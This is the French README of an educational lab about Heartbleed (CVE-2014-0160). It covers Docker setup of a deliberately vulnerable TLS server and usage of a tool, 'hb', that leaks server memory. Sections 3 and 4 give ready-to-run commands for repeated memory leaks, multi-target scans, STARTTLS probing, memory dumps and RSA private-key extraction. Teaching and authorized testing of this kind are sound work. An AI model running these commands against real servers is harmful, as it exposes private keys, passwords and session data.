# heartbleed-box
 
**Projet pédagogique de sécurité réseau** — environnement de laboratoire pour l'étude de **CVE-2014-0160 (Heartbleed)**, une vulnérabilité historique majeure du protocole TLS/DTLS dans OpenSSL.
 
> ## ⚠️ Cadre d'utilisation — à lire avant toute manipulation
>
> Cet environnement et l'outil `hb` sont fournis **exclusivement à des fins pédagogiques et de recherche en sécurité**, dans les conditions suivantes :
>
> - Utilisation sur des **systèmes isolés** (conteneurs locaux, labs de formation, environnements sandbox sans accès à des réseaux tiers) ;
> - Ou sur des cibles pour lesquelles vous disposez d'une **autorisation écrite explicite** (test d'intrusion contractuel, programme de bug bounty, environnement d'entreprise avec accord préalable) ;
> - Toute utilisation contre des systèmes tiers sans autorisation constitue une infraction pénale dans la plupart des juridictions (en France notamment, articles 323-1 et suivants du Code pénal).
>
> Le conteneur Docker fourni ici simule volontairement un serveur TLS vulnérable, **uniquement en local**, pour permettre l'apprentissage sans risque.
 
---
 
## Sommaire
 
1. [Contexte : qu'est-ce que Heartbleed ?](#1-contexte--quest-ce-que-heartbleed-)
2. [Construire et démarrer le serveur vulnérable (Docker)](#2-construire-et-démarrer-le-serveur-vulnérable-docker)
3. [Utilisation de l'outil `hb`](#3-utilisation-de-loutil-hb)
4. [Exemples de commandes commentés](#4-exemples-de-commandes-commentés)
5. [Références](#5-références)
 
---
 
## 1. Contexte : qu'est-ce que Heartbleed ?
 
Heartbleed est une vulnérabilité de type **lecture hors limites** (*buffer over-read*) qui affecte les implémentations TLS et DTLS d'OpenSSL dans les versions **1.0.1 à 1.0.1f** (corrigée en 1.0.1g, publiée en avril 2014).
 
Le défaut se situe dans l'implémentation de l'extension **Heartbeat** du protocole TLS (RFC 6520) : un client envoie un petit paquet contenant une donnée et une longueur annoncée ; le serveur est censé renvoyer exactement cette donnée. À cause d'une absence de vérification, un attaquant peut annoncer une longueur supérieure à la donnée réellement envoyée, forçant le serveur à renvoyer jusqu'à 64 Ko de mémoire adjacente du processus — mémoire pouvant contenir des clés privées TLS, des identifiants de session, des mots de passe ou d'autres données sensibles.
 
Cette vulnérabilité est intéressante d'un point de vue pédagogique car elle illustre plusieurs concepts fondamentaux :
- les dangers d'une absence de validation des entrées (longueur déclarée vs longueur réelle) ;
- l'exploitation de bugs mémoire à distance, sans écriture ni exécution de code arbitraire (contrairement à un débordement de tampon classique) ;
- l'impact que peut avoir une vulnérabilité dans une bibliothèque largement utilisée (OpenSSL équipait une grande partie des serveurs web à l'époque).
 
Référence officielle : [NVD — CVE-2014-0160](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
 
---
 
## 2. Construire et démarrer le serveur vulnérable (Docker)
 
La configuration Docker Compose lance le serveur TLS volontairement vulnérable et un backend local de démonstration. Gardez cet environnement sur votre machine et utilisez uniquement des données fictives.
 
### 2.1 Construire l'image
 
Depuis la racine du dépôt :
 
```bash
./build.sh
```

Cette commande construit le serveur TLS de laboratoire et le backend local de démonstration.
 
### 2.2 Vérifier les images construites
 
```bash
docker compose images
```
 
### 2.3 Démarrer les services
 
```bash
./run.sh
```

Si vous aviez lancé l'ancienne version avec `docker run`, vérifiez d'abord si son conteneur existe :

```bash
docker ps -a --filter 'name=^/heartbleed-box$' --format '{{.Names}}'
```

Si cette commande affiche exactement `heartbleed-box`, arrêtez cet ancien conteneur avec `docker stop heartbleed-box`. Si elle n'affiche rien, il n'y a rien à arrêter : continuez avec `./run.sh`.

Ouvrez ensuite ces pages dans votre navigateur (le certificat TLS local peut afficher un avertissement) :

- Accueil : `https://localhost:4433/`
- Explication : `https://localhost:4433/heartbleed/`
- Démonstration : `https://localhost:4433/demo/`
 
**Sous Windows :**
 
```bash
docker compose up --build
```
 
> Le service web est limité à 512 Mio de mémoire dans `compose.yaml`.
 
### 2.4 Vérifier l'état et les logs
 
```bash
docker compose ps
docker compose logs -f
```
 
### 2.5 Arrêter et nettoyer (optionnel)
 
```bash
docker compose down
```

Cette commande arrête et supprime les conteneurs et le réseau Compose ; les images construites restent disponibles.

### 2.6 Pages, compteur et backend de démonstration

Le formulaire envoie ses données à `POST /submit`. Nginx transmet la requête au service Python `backend`, qui calcule un hash `scrypt` avec un sel aléatoire, puis le jette : aucun mot de passe ni hash n'est enregistré et il n'y a pas de véritable authentification.

L'application comporte trois pages : l'accueil (`/`), l'explication pédagogique (`/heartbleed/`) et le formulaire (`/demo/`). Le compteur indique une estimation des navigateurs actifs au cours des 60 dernières secondes. Il utilise un identifiant aléatoire temporaire en mémoire, sans conserver d'adresse IP ; ce nombre ne représente pas nécessairement des personnes distinctes.

**Utilisez uniquement des identifiants fictifs.** Le serveur TLS de ce laboratoire est volontairement vulnérable à Heartbleed ; le hachage côté backend ne rend pas sûr l'envoi de vrais mots de passe à travers ce serveur.

### 2.7 Topologie réseau

Le client navigateur accède au service web publié sur le port `4433`. L'opérateur peut aussi lancer `hb` comme client de test contre le serveur vulnérable, uniquement dans le laboratoire isolé. Le backend Python est joignable par Nginx sur le réseau privé créé par Docker Compose ; son port `8000` n'est pas publié sur la machine hôte.

```mermaid
flowchart LR
    client["Client normal<br/>Navigateur"]
    operator["Attaquant / opérateur autorisé<br/>outil hb"]
    subgraph compose["Docker Compose · laboratoire local"]
        web["Serveur vulnérable<br/>Nginx + OpenSSL<br/>TLS :4433"]
        backend["Backend de démonstration<br/>Python · HTTP :8000"]
    end

    client -->|"HTTPS localhost:4433<br/>pages et formulaire"| web
    web -->|"HTML, CSS, JavaScript"| client
    web -->|"POST /submit<br/>GET /api/presence"| backend
    backend -->|"Réponse texte ou JSON"| web
    operator -->|"Test TLS Heartbeat<br/>cible du laboratoire uniquement"| web
    web -.->|"Réponse de test ; le serveur vulnérable<br/>peut exposer des données en mémoire"| operator
```

Le port hôte `4433` est redirigé vers le port `4433` de Nginx. Les appels au backend passent par le nom de service Compose `backend` ; ils ne sont pas directement accessibles depuis l'hôte.

Le chemin `hb` → serveur est réservé à une démonstration autorisée sur ce laboratoire local ; ne dirigez pas l'outil vers des systèmes tiers.
 
---
 
## 3. Utilisation de l'outil `hb`
 
`hb` est un exécutable (compilé via PyInstaller) qui envoie des requêtes Heartbeat TLS forgées vers une cible, afin d'observer si le serveur répond avec des données au-delà de ce qui a été envoyé — signe de vulnérabilité — et, le cas échéant, de rechercher des fragments de clé privée RSA dans la mémoire renvoyée.
 
### Syntaxe générale
 
```bash
./hb <serveur> [options]
```
 
**Sous Windows** (exécution via un conteneur Ubuntu jetable) :
 
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb <serveur> [options]
```
 
### Options disponibles
 
| Option | Description |
|---|---|
| `-h`, `--help` | Affiche l'aide et quitte. |
| `-p PORT`, `--port=PORT` | Port TCP cible. Défaut : `443`. |
| `-l LEN`, `--length=LEN` | Taille de la charge mémoire demandée dans la requête Heartbeat. Défaut : `0x4000` (16 Ko). |
| `-n NUM`, `--num=NUM` | Nombre de requêtes/connexions successives à envoyer. Défaut : `1`. |
| `-s`, `--starttls` | Envoie une commande `STARTTLS` avant la négociation TLS — nécessaire pour les protocoles qui démarrent en clair (SMTP, POP, IMAP, FTP…). |
| `-f FILEIN`, `--filein=FILEIN` | Fichier listant plusieurs cibles, une par ligne (`IP`, `hôte`, `IP:port` ou `hôte:port`). |
| `-v`, `--verbose` | Sortie verbeuse (détails de la négociation, des paquets envoyés/reçus). |
| `-x`, `--hexdump` | Affiche la mémoire récupérée sous forme de dump hexadécimal. |
| `-r RAWOUTFILE`, `--rawoutfile=RAWOUTFILE` | Sauvegarde les données brutes récupérées dans un fichier binaire. |
| `-a ASCIIOUTFILE`, `--asciioutfile=ASCIIOUTFILE` | Sauvegarde les données imprimables (ASCII) dans un fichier texte. |
| `-d`, `--donotdisplay` | Supprime l'affichage à l'écran (utile pour des campagnes longues avec beaucoup de connexions). |
| `-e`, `--extractkey` | Tente de reconstituer une clé privée RSA à partir des fragments mémoire récupérés. Nécessite `openssl` et `pyasn1` installés. |
 
---
 
## 4. Exemples de commandes commentés
 
### 4.1 Test simple sur le conteneur local
 
Vérifie rapidement si le serveur répond de façon anormale (fuite mémoire) sur le port mappé `4433` :
 
```bash
./hb ip_du_serveur -p 4433 -v
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -v
```
 
### 4.2 Scan répété avec ajustement de la taille mémoire
 
Envoie 20 requêtes successives en demandant 16 Ko de mémoire à chaque fois, pour augmenter les chances de capturer des données exploitables :
 
```bash
./hb ip_du_serveur -p 4433 -l 0x4000 -n 20 -v
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -l 0x4000 -n 20 -v
```
 
### 4.3 Scan d'une liste de cibles
 
Utile pour tester plusieurs machines de lab en une seule commande. Créez un fichier `targets.txt` :
 
```text
192.168.1.10:4433
```
 
Puis lancez :
 
```bash
./hb -f targets.txt -n 10 -v
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb -f targets.txt -n 10 -v
```
 
### 4.4 Test sur un service STARTTLS (ex. SMTP)
 
Pour les protocoles où TLS est négocié après une commande en clair :
 
```bash
./hb mail.exemple.local -p 25 -s -v
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb mail.exemple.local -p 25 -s -v
```
 
### 4.5 Sauvegarde des données (brut, ASCII, hexdump)
 
Pour analyser les résultats après coup, sans dépendre de l'affichage terminal :
 
```bash
./hb ip_du_serveur -p 4433 -n 50 -x -r dump_brut.bin -a dump_ascii.txt
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -n 50 -x -r dump_brut.bin -a dump_ascii.txt
```
 
### 4.6 Tentative d'extraction de clé privée RSA
 
Multiplie les connexions (`-n 200`) pour maximiser les chances de récupérer des fragments de clé, masque l'affichage (`-d`) pour ne pas noyer le terminal, et conserve une copie brute (`-r`) pour analyse :
 
```bash
./hb ip_du_serveur -p 4433 -n 200 -d -e -r mem_capture.bin
```
 
**Windows :**
```bash
docker run --rm -it -v "${PWD}:/app" -w /app ubuntu:22.04 ./hb ip_du_serveur -p 4433 -n 200 -d -e -r mem_capture.bin
```
 
> ℹ️ L'extraction de clé n'est pas garantie : elle dépend de ce qui se trouve en mémoire au moment précis de la requête. C'est normal, dans un lab, de devoir multiplier les tentatives — c'est d'ailleurs ce qui illustre bien le caractère probabiliste de cette classe de vulnérabilité.
 
---
 
## 5. Références
 
- [NVD — CVE-2014-0160](https://nvd.nist.gov/vuln/detail/CVE-2014-0160)
- [CERT-FR — CERTFR-2014-AVI-156](https://www.cert.cyber.gouv.fr/avis/CERTFR-2014-AVI-156)
- [CISA — OpenSSL Heartbleed Vulnerability](https://www.cisa.gov/news-events/alerts/2014/04/08/openssl-heartbleed-vulnerability-cve-2014-0160)
 